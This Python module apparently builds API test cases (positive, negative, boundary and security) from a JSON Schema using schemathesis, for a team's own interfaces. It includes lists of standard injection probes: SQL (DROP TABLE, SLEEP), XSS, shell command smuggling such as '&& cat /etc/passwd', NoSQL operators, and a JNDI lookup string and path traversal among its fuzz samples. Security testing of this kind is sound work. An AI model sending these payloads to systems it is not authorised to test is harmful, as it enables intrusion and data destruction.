"""基于 schemathesis + hypothesis 生成非业务接口用例。

输入：接口信息（method/url/config）+ 该接口请求体的 JSON Schema + 选中的角度类型。
输出：可直接作为 ApiTestCase 入库的 [{name, config}, ...]。
"""
from __future__ import annotations

import copy
import itertools
import json
import random
import re
import zlib
from typing import Any
from urllib.parse import urlsplit

from .case_types import TYPE_MAP

# 每个角度最多生成多少条（防止字段多时爆炸）
DEFAULT_PER_ANGLE = 3


def _pairs_to_dict(pairs: Any) -> dict:
    """config 里 params/headers 兼容 dict 或 [{key,value,enabled}] 列表，返回 {key:value}（仅 enabled）。"""
    if isinstance(pairs, dict):
        return {str(k): v for k, v in pairs.items() if v is not None and str(k).strip()}
    if isinstance(pairs, list):
        out: dict = {}
        for it in pairs:
            if isinstance(it, dict) and it.get("enabled", True) and str(it.get("key", "")).strip():
                out[str(it["key"])] = it.get("value")
        return out
    return {}


def _dict_to_pairs(d: dict) -> list:
    """转成执行器期望的 [{key,value,enabled}] 列表格式。"""
    return [{"key": str(k), "value": v, "enabled": True} for k, v in d.items() if str(k).strip()]


# 常见字符串格式识别（用于把 body_text 样本里的字符串打上 format，驱动格式类负向用例）
_FORMAT_PATTERNS: list[tuple[str, re.Pattern]] = [
    ("email", re.compile(r"^[^@\s]+@[^@\s]+\.[^@\s]+$")),
    ("uuid", re.compile(r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$")),
    ("ipv4", re.compile(r"^(\d{1,3}\.){3}\d{1,3}$")),
    ("date-time", re.compile(r"^\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}(:\d{2})?")),
    ("date", re.compile(r"^\d{4}-\d{2}-\d{2}$")),
    ("uri", re.compile(r"^https?://\S+$")),
]


def _detect_format(value: Any) -> str | None:
    """按样本值识别 format；命中即返回（email 优先于 uri）。"""
    if not isinstance(value, str):
        return None
    for fmt, pat in _FORMAT_PATTERNS:
        if pat.match(value):
            return fmt
    return None


def _augment_formats(schema: Any, sample: Any) -> Any:
    """递归给 schema 的字符串叶子补 format（依据同位置的样本值），原地返回 schema。"""
    if not isinstance(schema, dict):
        return schema
    if schema.get("type") == "string" and "format" not in schema:
        fmt = _detect_format(sample)
        if fmt:
            schema["format"] = fmt
    props = schema.get("properties")
    if isinstance(props, dict) and isinstance(sample, dict):
        for k, sub in props.items():
            _augment_formats(sub, sample.get(k))
    items = schema.get("items")
    if isinstance(items, dict) and isinstance(sample, list) and sample:
        _augment_formats(items, sample[0])
    return schema


def infer_schema_from_body_text(text: str | None) -> dict | None:
    """genson 从请求体样本推断结构 + 正则补 format；非 JSON 返回 None。"""
    if not text or not str(text).strip():
        return None
    try:
        obj = json.loads(text)
    except Exception:
        return None
    if not isinstance(obj, dict) or not obj:
        return None
    from genson import SchemaBuilder
    builder = SchemaBuilder()
    builder.add_object(obj)
    schema = builder.to_schema()
    schema.pop("$schema", None)
    return _augment_formats(schema, obj)

# 各注入类 payload
INJECTION_PAYLOADS: dict[str, list[str]] = {
    "sql": [
        "' OR '1'='1", "'; DROP TABLE users; --", "1' AND SLEEP(5)--",
        "admin'--", "1 UNION SELECT NULL,NULL--",
    ],
    "xss": [
        "<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>",
        "javascript:alert(1)", "<svg/onload=alert(1)>",
    ],
    "cmd": [
        "; ls -la", "| whoami", "`id`", "$(uname -a)",
        "& dir &", "&& cat /etc/passwd",
    ],
    "json": [
        "{\"$gt\":\"\"}", "{\"$ne\":null}", "]]}//", "\"}, {\"x\":",
    ],
    "nosql": [
        "{\"$gt\":\"\"}", "true, $where: '1 == 1'", "[$ne]=1",
        "{\"$regex\":\".*\"}",
    ],
}

FUZZ_SAMPLES = [
    "A" * 5000, "\x00\x01\x02", "NaN", "1e999", "undefined",
    "{{7*7}}", "${jndi:ldap://x/a}", "" * 100, "..\\..\\..\\windows\\win.ini",
]

# 视为鉴权的 header 名（小写匹配）
AUTH_HEADERS = {"authorization", "token", "api-key", "apikey", "x-api-key",
                "cookie", "x-token", "x-access-token"}


# --------------------------------------------------------------------------- #
# schema 工具
# --------------------------------------------------------------------------- #
def _force_clean(schema: Any) -> Any:
    """递归给 object 类型补 additionalProperties:false，避免 schemathesis 生成垃圾字段。"""
    if not isinstance(schema, dict):
        return schema
    s = dict(schema)
    if s.get("type") == "object" or "properties" in s:
        s["additionalProperties"] = False
    props = s.get("properties")
    if isinstance(props, dict):
        s["properties"] = {k: _force_clean(v) for k, v in props.items()}
    items = s.get("items")
    if isinstance(items, dict):
        s["items"] = _force_clean(items)
    for k in ("allOf", "anyOf", "oneOf"):
        if isinstance(s.get(k), list):
            s[k] = [_force_clean(x) for x in s[k]]
    return s


def _properties(schema: dict) -> dict[str, dict]:
    return schema.get("properties") or {}


def _required(schema: dict) -> list[str]:
    return list(schema.get("required") or [])


# --------------------------------------------------------------------------- #
# OpenAPI 构造 + 有效值生成
# --------------------------------------------------------------------------- #
def _build_openapi(method: str, path: str, body_schema: dict | None, query_params: list[str]) -> dict:
    parameters = [
        {"name": p, "in": "query", "schema": {"type": "string"}}
        for p in query_params
    ]
    operation: dict[str, Any] = {
        "operationId": "op",
        "responses": {"200": {"description": "ok"}},
    }
    if parameters:
        operation["parameters"] = parameters
    if body_schema:
        operation["requestBody"] = {
            "content": {"application/json": {"schema": _force_clean(body_schema)}}
        }
    return {
        "openapi": "3.0.0",
        "info": {"title": "gen", "version": "1"},
        "paths": {path or "/": {method.lower(): operation}},
    }


def _draw_valid_bodies(method: str, path: str, body_schema: dict | None,
                       query_params: list[str], n: int,
                       rng: "random.Random | None" = None) -> list[dict[str, Any]]:
    """用 schemathesis 画 n 个合法请求，返回 [{body, query, headers}, ...]。

    传入 seeded rng 可让每次画出的模板确定（避免重新生成时数量漂移）。
    """
    from schemathesis.openapi import from_dict

    doc = _build_openapi(method, path, body_schema, query_params)
    sch = from_dict(doc)
    op = list(sch.get_all_operations())[0].ok()
    strat = sch.get_case_strategy(op)
    out = []
    for _ in range(n):
        case = strat.example(random=rng)
        out.append({
            "body": copy.deepcopy(getattr(case, "body", None)),
            "query": copy.deepcopy(getattr(case, "query", None) or {}),
            "headers": copy.deepcopy(getattr(case, "headers", None) or {}),
        })
    return out


# --------------------------------------------------------------------------- #
# 变异小工具
# --------------------------------------------------------------------------- #
def _wrong_type_value(prop: dict) -> Any:
    t = prop.get("type")
    if t == "string":
        return 12345
    if t in ("integer", "number"):
        return "not-a-number"
    if t == "boolean":
        return "true"
    if t == "array":
        return "not-an-array"
    if t == "object":
        return "not-an-object"
    return None


def _bad_format_value(prop: dict) -> Any:
    fmt = prop.get("format")
    samples = {
        "email": "not-an-email",
        "uuid": "not-a-uuid",
        "uri": "ht!tp://bad url",
        "date": "2026-13-40",
        "date-time": "not-a-datetime",
        "ipv4": "999.999.999.999",
    }
    return samples.get(fmt, "!@#$%^&*()_+-=[]{}|")


def _cap(values: list, n: int) -> list:
    return values[:n]


# --------------------------------------------------------------------------- #
# 主入口
# --------------------------------------------------------------------------- #
def _is_notset(v: Any) -> bool:
    """schemathesis 对未设置的可选字段用 NotSet 哨兵，无法被 json 序列化。"""
    return type(v).__name__ == "NotSet"


def _clean_notset(obj: Any) -> Any:
    """递归移除 NotSet 哨兵（字典中删键、列表中跳过、叶子转 None），保证可 JSON 序列化。"""
    if isinstance(obj, dict):
        return {k: _clean_notset(v) for k, v in obj.items() if not _is_notset(v)}
    if isinstance(obj, list):
        return [_clean_notset(v) for v in obj if not _is_notset(v)]
    if _is_notset(obj):
        return None
    return obj


def generate_cases(interface: dict, body_schema: dict | None,
                   selected_keys: list[str], per_angle: int = DEFAULT_PER_ANGLE
                   ) -> list[dict]:
    """生成用例。interface: {method, url, config:{params,headers,...}}."""
    method = (interface.get("method") or "GET").upper()
    url = interface.get("url") or ""
    # 确定性种子：同一接口永远生成同样的用例（数量/名字不漂移，避免"越生越少"）
    seed = zlib.crc32(f"{method}|{url}".encode("utf-8")) & 0xFFFFFFFF
    rng = random.Random(seed)
    cfg = interface.get("config") or {}
    base_headers = _pairs_to_dict(cfg.get("headers"))
    base_params = _pairs_to_dict(cfg.get("params"))
    query_params = list(base_params.keys())
    # 原始 params 统一成列表格式，供未变异 query 的用例直接复用
    orig_params_pairs = (cfg.get("params") if isinstance(cfg.get("params"), list)
                         else _dict_to_pairs(base_params))
    timeout = cfg.get("timeout", 10)
    verify_ssl = cfg.get("verify_ssl", True)

    # 解析 body_text 样本值：schema 无 min/max 时，用样本值兜底推导数字边界
    sample_values: dict[str, Any] = {}
    try:
        _sb = json.loads(cfg.get("body_text") or "")
        if isinstance(_sb, dict):
            sample_values = dict(_sb)
    except Exception:
        pass

    path = urlsplit(url).path or "/"

    # 没有 schema 也没有查询参数时，只能生成安全/空类的少量用例
    has_body = bool(body_schema)
    has_query = bool(query_params)

    # 预画若干合法请求做模板
    templates: list[dict] = []
    if has_body or has_query:
        try:
            templates = _draw_valid_bodies(method, path, body_schema or {"type": "object"},
                                           query_params, n=max(per_angle, 3), rng=rng)
        except Exception:
            templates = []

    # 有真实样本时，模板 body 以样本为准（保留中文等真实值），避免 schemathesis 画出乱码般的随机字符串
    if sample_values:
        for t in templates:
            if isinstance(t.get("body"), dict):
                t["body"] = copy.deepcopy(sample_values)

    schema_props = _properties(body_schema) if has_body else {}
    required = _required(body_schema) if has_body else []

    # 原始 body_mode：query 变异用例需保持请求体原样
    orig_body_mode = cfg.get("body_mode") or ("json" if cfg.get("body_text") else "none")

    def _infer_prop(value: Any) -> dict:
        """根据样本值推断字段类型（用于 query 参数，它们没有 schema）。"""
        if isinstance(value, bool):
            return {"type": "boolean"}
        if isinstance(value, int):
            return {"type": "integer"}
        if isinstance(value, float):
            return {"type": "number"}
        if isinstance(value, str):
            s = value.strip()
            if s.lstrip("-").isdigit():
                return {"type": "integer"}
            try:
                float(s); return {"type": "number"}
            except ValueError:
                pass
            prop = {"type": "string"}
            fmt = _detect_format(value)
            if fmt:
                prop["format"] = fmt
            return prop
        return {"type": "string"}

    # query 参数按样本值推断出类型，纳入字段级变异
    query_props = {f: _infer_prop(base_params.get(f)) for f in query_params}
    # 统一变异目标：(位置, 字段名, 字段schema, 样本值)
    targets = [( "body", f, schema_props[f], sample_values.get(f)) for f in schema_props]
    targets += [("query", f, query_props[f], base_params.get(f)) for f in query_params]
    # 同时出现在 body 与 query 的同名字段（如 ids），用例名需加位置后缀避免互相覆盖
    ambiguous = set(schema_props) & set(query_params)
    def _floc(field: str, loc: str) -> str:
        return f"{field}({loc})" if field in ambiguous else field

    results: list[dict] = []
    seen_names: set[str] = set()

    def add(name_suffix: str, body: Any = None, query: dict | None = None,
            headers: dict | None = None, body_mode: str = "json"):
        label = TYPE_MAP.get(key, {}).get("label", key)
        name = f"[{label}] {name_suffix}"
        if name in seen_names:
            return
        seen_names.add(name)
        # 清理 schemathesis 的 NotSet 哨兵（未设置的可选字段），否则 json.dumps 会抛 TypeError
        if body is not None:
            body = _clean_notset(body)
        if query is not None:
            query = _clean_notset(query)
        hdrs = dict(headers) if headers is not None else dict(base_headers)
        hdrs = {k: v for k, v in hdrs.items() if v is not None}
        config = {
            "method": method,
            "url": url,
            "params": _dict_to_pairs(query) if query is not None else orig_params_pairs,
            "headers": _dict_to_pairs(hdrs),
            "body_mode": body_mode if (body is not None or body_mode != "json") else "none",
            "body_text": json.dumps(body, ensure_ascii=False) if body is not None else cfg.get("body_text", ""),
            "form": [],
            "timeout": timeout,
            "verify_ssl": verify_ssl,
        }
        results.append({
            "name": name,
            "config": config,
            "assertions": {"expected_status": "200", "checks": []},
        })

    def _valid_body() -> dict:
        # 优先用真实样本（保留中文等真实值），其次用模板，最后退化
        if sample_values:
            return copy.deepcopy(sample_values)
        for t in templates:
            if isinstance(t.get("body"), dict):
                return copy.deepcopy(t["body"])
        # 退化：取必填+各属性一个合法标量
        return {k: _scalar_valid(schema_props.get(k, {})) for k in required} or {}

    def _mut(suffix: str, loc: str, field: str, value: Any):
        """把某字段设为 value：body 字段改请求体，query 字段改查询参数（请求体保持原样）。"""
        # 同名字段跨 body/query 时，用例名带位置以免互相覆盖
        if field in ambiguous:
            suffix = f"{suffix}({loc})"
        if loc == "body":
            b = _valid_body()
            b[field] = value
            add(suffix, body=b)
        else:
            q = dict(base_params)
            q[field] = "" if value is None else value
            add(suffix, query=q, body_mode=orig_body_mode)

    def _scalar_valid(prop: dict) -> Any:
        t = prop.get("type")
        if t == "string":
            return "abc"
        if t == "integer":
            return int(prop.get("minimum", 0)) if prop.get("minimum") is not None else 1
        if t == "number":
            return 1.0
        if t == "boolean":
            return True
        return "x"

    # ---- 默认请求（必须存在）----
    # 与录入接口完全一致的原样请求（同 method/url/params/headers/body），无条件生成并置于第一条，
    # 先验证"录进来的请求本身"是否通过，再看各类变异用例。
    default_name = "[默认请求] 正常"
    results.append({
        "name": default_name,
        "config": {
            "method": method,
            "url": url,
            "params": orig_params_pairs,
            "headers": _dict_to_pairs(base_headers),
            "body_mode": orig_body_mode,
            "body_text": cfg.get("body_text") or "",
            "form": cfg.get("form") or [],
            "timeout": timeout,
            "verify_ssl": verify_ssl,
        },
        "assertions": {"expected_status": "200", "checks": []},
    })
    seen_names.add(default_name)

    # ---- 按选中类型分发 ----
    for key in selected_keys:
        if key not in TYPE_MAP:
            continue

        # 正向 -------------------------------------------------------------
        if key == "pos_default":
            continue  # 默认请求已无条件生成并置于第一条
        if key == "pos_valid":
            for i, t in enumerate(_cap(templates, per_angle)):
                add(f"语义合法-完整参数-{i + 1}", body=t.get("body"))
        elif key == "pos_required_only":
            for i, t in enumerate(_cap(templates, per_angle)):
                b = t.get("body")
                if isinstance(b, dict):
                    only = {k: b[k] for k in required if k in b}
                    add(f"仅必要字段-{i + 1}", body=only or {k: _scalar_valid(schema_props[k]) for k in required})
        elif key == "pos_enum":
            enum_fields = {k: v.get("enum") for k, v in schema_props.items()
                           if isinstance(v, dict) and v.get("enum")}
            if enum_fields:
                combos = list(itertools.product(*enum_fields.values()))
                base = _valid_body()
                for i, combo in enumerate(_cap(combos, per_angle * 2)):
                    b = copy.deepcopy(base)
                    b.update(dict(zip(enum_fields.keys(), combo)))
                    add(f"枚举组合-{i + 1}", body=b)
        elif key == "pos_other":
            for i, t in enumerate(_cap(templates, per_angle)):
                add(f"其他正向-{i + 1}", body=t.get("body"))

        # 负向 -------------------------------------------------------------
        elif key == "neg_missing_required":
            base = _valid_body()
            for field in _cap(required, per_angle):
                b = {k: v for k, v in base.items() if k != field}
                add(f"缺失必填-{_floc(field, 'body')}", body=b)
            for field in _cap(query_params, per_angle):
                q = {k: v for k, v in base_params.items() if k != field}
                add(f"缺失必填-{_floc(field, 'query')}", query=q, body_mode=orig_body_mode)
        elif key == "neg_type":
            for loc, field, prop, _sv in _cap(targets, per_angle * 2):
                _mut(f"类型错误-{field}", loc, field, _wrong_type_value(prop))
        elif key == "neg_format":
            fmt_targets = [t for t in targets if t[2].get("format")]
            for loc, field, prop, _sv in (_cap(fmt_targets, per_angle * 2)
                                          or _cap(targets, per_angle * 2)):
                _mut(f"格式错误-{field}", loc, field, _bad_format_value(prop))
        elif key == "neg_invalid":
            for loc, field, _prop, _sv in _cap(targets, per_angle * 2):
                _mut(f"无效值-{field}", loc, field, rng.choice(FUZZ_SAMPLES))
        elif key == "neg_semantic":
            for loc, field, prop, _sv in _cap(targets, per_angle * 2):
                if prop.get("type") in ("integer", "number"):
                    _mut(f"语义非法-{field}", loc, field, -999999)
                elif prop.get("type") == "string":
                    _mut(f"语义非法-{field}", loc, field, "\x00\x00")
        elif key == "neg_other":
            for i, t in enumerate(_cap(templates, per_angle)):
                b = t.get("body")
                if isinstance(b, dict) and b:
                    b = copy.deepcopy(b); b.pop(next(iter(b)), None)
                add(f"其他负向-{i + 1}", body=b)

        # 边界值 -----------------------------------------------------------
        elif key == "bnd_extreme":
            for loc, field, prop, sv in _cap(targets, per_angle * 2):
                if prop.get("type") in ("integer", "number"):
                    if "maximum" in prop:
                        v = prop["maximum"]
                    elif "minimum" in prop:
                        v = prop["minimum"]
                    elif isinstance(sv, (int, float)) and not isinstance(sv, bool):
                        v = sv  # 无约束时样本值作为合法边界锚点
                    else:
                        continue
                    _mut(f"边界极值-{field}", loc, field, v)
                elif prop.get("type") == "string":
                    if "maxLength" in prop:
                        v = "a" * int(prop["maxLength"])
                    elif "minLength" in prop:
                        v = "a" * max(1, int(prop["minLength"]))
                    else:
                        continue
                    _mut(f"边界极值-{field}", loc, field, v)
        elif key == "bnd_exceed":
            for loc, field, prop, sv in _cap(targets, per_angle * 2):
                if prop.get("type") in ("integer", "number"):
                    if "maximum" in prop:
                        lo, hi = prop["maximum"], prop["maximum"] + 1
                    elif "minimum" in prop:
                        lo, hi = prop["minimum"] - 1, prop["minimum"]
                    elif isinstance(sv, (int, float)) and not isinstance(sv, bool):
                        # 无 min/max 时用样本值 ±1 兜底，保证每个数字字段都有越界用例
                        lo, hi = sv - 1, sv + 1
                    else:
                        continue
                    _mut(f"越界上界-{field}", loc, field, hi)
                    _mut(f"越界下界-{field}", loc, field, lo)
                elif prop.get("type") == "string":
                    if "maxLength" in prop:
                        _mut(f"超长-{field}", loc, field, "a" * (int(prop["maxLength"]) + 1))
                    elif "minLength" in prop and int(prop["minLength"]) > 0:
                        _mut(f"过短-{field}", loc, field, "a" * max(0, int(prop["minLength"]) - 1))
        elif key == "bnd_null_empty":
            for loc, field, _prop, _sv in _cap(targets, per_angle * 2):
                _mut(f"空值-{field}", loc, field, None)
        elif key == "bnd_string_len":
            str_targets = [t for t in targets if t[2].get("type") == "string"]
            for loc, field, _prop, _sv in _cap(str_targets, per_angle * 2):
                _mut(f"字符串过长-{field}", loc, field, "Z" * 1000)
                _mut(f"字符串过短-{field}", loc, field, "")

        # 安全性 -----------------------------------------------------------
        elif key == "sec_auth":
            auth_keys = [k for k in base_headers if k.lower() in AUTH_HEADERS]
            if auth_keys:
                # 对每个鉴权头生成至少 2 条：移除 / 篡改为无效值（designorder 的 x-access-token 是重点）
                for ak in auth_keys:
                    stripped = {k: v for k, v in base_headers.items() if k.lower() != ak.lower()}
                    add(f"鉴权控制-移除{ak}", body=_valid_body() or None,
                        headers=stripped or {"X-No-Auth": "1"})
                for ak in auth_keys:
                    modified = dict(base_headers)
                    modified[ak] = "invalid_token_0000"
                    add(f"鉴权控制-无效{ak}", body=_valid_body() or None, headers=modified)
            else:
                add("鉴权控制-移除凭证", body=_valid_body() or None, headers={"X-No-Auth": "1"})
        elif key in ("sec_sql", "sec_xss", "sec_cmd", "sec_json", "sec_nosql", "sec_fuzz"):
            kind = {"sec_sql": "sql", "sec_xss": "xss", "sec_cmd": "cmd",
                    "sec_json": "json", "sec_nosql": "nosql", "sec_fuzz": "fuzz"}[key]
            str_targets = [t for t in targets if t[2].get("type") == "string"] or targets
            for loc, field, _prop, _sv in _cap(str_targets, per_angle * 2):
                payloads = FUZZ_SAMPLES if kind == "fuzz" else INJECTION_PAYLOADS[kind]
                _mut(f"{kind}-{field}", loc, field, rng.choice(payloads))

    return results
